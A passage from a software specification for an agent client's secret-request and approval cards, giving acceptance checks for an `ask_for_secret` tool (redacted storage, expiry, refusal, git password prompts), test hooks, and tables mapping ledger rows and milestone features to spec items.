  - a. Given a Claude Code agent calling `ask_for_secret`, when "abc" is given for an hour, then the tool's answer names a file that holds "abc", readable by this account alone, no frame, stored turn, log or trace holds "abc", and an hour later the file is gone.
  - b. Given a command that prints the file, then its output shows the value covered.
  - c. Given `git push` that wants a password in a thread of Codex's and one of Trebell Native's, then the card names git, the host and the account, and the push goes on with what was typed; given 5 minutes without an answer, then it fails as it does without one.
  - d. Given Refuse with "Use the test registry", then the agent reads that, and a second call in the same turn has no card.
  - e. Given half a password typed and the window loaded again, then the card is there with an empty field and says why.
  - f. Given "Forget it" on the line, then the file is gone and the line says so.
- **Test hooks:** `data-tb="request.secret"` with `data-tb-name`, `data-tb-for="file|prompt|server"` and `data-tb-program`; `data-tb="secret.input"`; `data-tb="secret.time"` with `data-tb-value="turn|hour|day"`; `data-tb="secret.give"`, `data-tb="secret.refuse"`; `data-tb="secret.line"` with `data-tb-state="given|over|forgotten|refused"`; schemas `questionParams`, `secretAnswer`.
- **Sources:** `src/secret-redactor.mjs:229-305`; `src/secret-broker.mjs:1-33`; `src/asked-questions.mjs:21-34`; `src/runtime-environment.mjs:202-228`; AGENTS-TOOLS-01; REQUEST-QUESTION-01; COMPOSER-SECRET-01.

## Later

- **M5:** the look of every card at every size, zoom and theme; where the keyboard goes after every answer.

## The ledger's request rows of M1

Every row of `ledger.md` in the requests area (REQ) with milestone M1, and the item that carries it. Rows marked (server) in the ledger are the server's; the cards show what the server sends.

| Ledger row | Carried by |
|---|---|
| LEDGER-REQ-1 | REQUEST-PLACE-01, REQUEST-QUESTION-01, restated: a question of a thread not shown waits on its row and shows in its thread, naming the thread where it shows outside it |
| LEDGER-REQ-2 | REQUEST-ANSWER-01, COMPONENT-PRESS-01 |
| LEDGER-REQ-3 | REQUEST-QUESTION-01 |
| LEDGER-REQ-4 | REQUEST-QUESTION-01 |
| LEDGER-REQ-5 | REQUEST-ANSWER-01 |
| LEDGER-REQ-6 | REQUEST-ANSWER-01, KEYS-LAYER-01 |
| LEDGER-REQ-7 | REQUEST-PLACE-01 |
| LEDGER-REQ-8 | REQUEST-ANSWER-01, restated: a card never takes the keyboard by itself, so only an Escape pressed in the card answers it |
| LEDGER-REQ-9 | REQUEST-APPROVAL-01 (the server words Trebell Native's cards) |
| LEDGER-REQ-10 | REQUEST-QUESTION-01 |
| LEDGER-REQ-11 | REQUEST-PLACE-01 |
| LEDGER-REQ-12 | REQUEST-QUESTION-01 |
| LEDGER-REQ-13 | REQUEST-ANSWER-01 |
| LEDGER-REQ-14 | COMPOSER-ACCESS-01, restated: a request follows the access level of its own thread, which the composer's pick changes from that thread's next message on (PRIN-THIN-01) |
| LEDGER-REQ-54 | REQUEST-PLACE-01 (a card waits until it is answered: the server gives approvals no time limit, WIRE-REQUEST-01) |
| LEDGER-REQ-55 | REQUEST-ANSWER-01, REQUEST-PLACE-01 |
| LEDGER-REQ-56 | REQUEST-PLACE-01, restated: a request shows in its own thread, and outside it on that thread's row and in the window's title |
| LEDGER-REQ-57 | REQUEST-APPROVAL-01, REQUEST-ANSWER-01, WIRE-CODEX-02 (Codex's older shapes) |
| LEDGER-REQ-64 | REQUEST-APPROVAL-01 |
| LEDGER-REQ-65 | REQUEST-APPROVAL-01 (the title and the access named), WIRE-CODEX-02 |

## What M4 adds: sizes and server work

The cards of REQUEST-APP-01 are the approval card's own code and stay in the first load with it (LEDGER-PERF-6). The card for a secret is a part of 3 KB gzip that loads with the page's first rest, and until it is there the card shows its title and that it is being opened.

| Id | What it adds | Item |
|---|---|---|
| S4-129 | A page an app or a server wants opened, as a card in every harness, and its end; questions that outlive a restart; the line that names a helper; the cards of a helper's thread in the thread that started it | REQUEST-APP-01, REQUEST-KEPT-01, REQUEST-ASKER-01, REQUEST-PLACE-01 |

The tool `ask_for_secret` and the program that asks for a command are S4-127 (COMPOSER-SECRET-01).

## Carried

What this chapter carries of M4. The rows and features of the conversation stand at the end of 03-conversation, those of the composer at the end of 04-composer.

### Ledger rows

| Row | Item |
|---|---|
| LEDGER-REQ-37 | REQUEST-APP-01 (check d), restated: the cross and Escape are the card's own, and act only with the keyboard in it |
| LEDGER-REQ-38 | REQUEST-APP-01 (check e), with REQUEST-FORM-01 for a form's Submit |
| LEDGER-REQ-39 | REQUEST-FORM-01 (there already); REQUEST-APP-01 (check h) |
| LEDGER-REQ-40 | REQUEST-APP-01 (checks a and g) |
| LEDGER-REQ-41 | REQUEST-APP-01 (check b), S4-129 |

### Features

| Feature | Item |
|---|---|
| P-357 | REQUEST-SECRET-01 (S4-127) |
| P-399 | REQUEST-KEPT-01 (S4-129) |
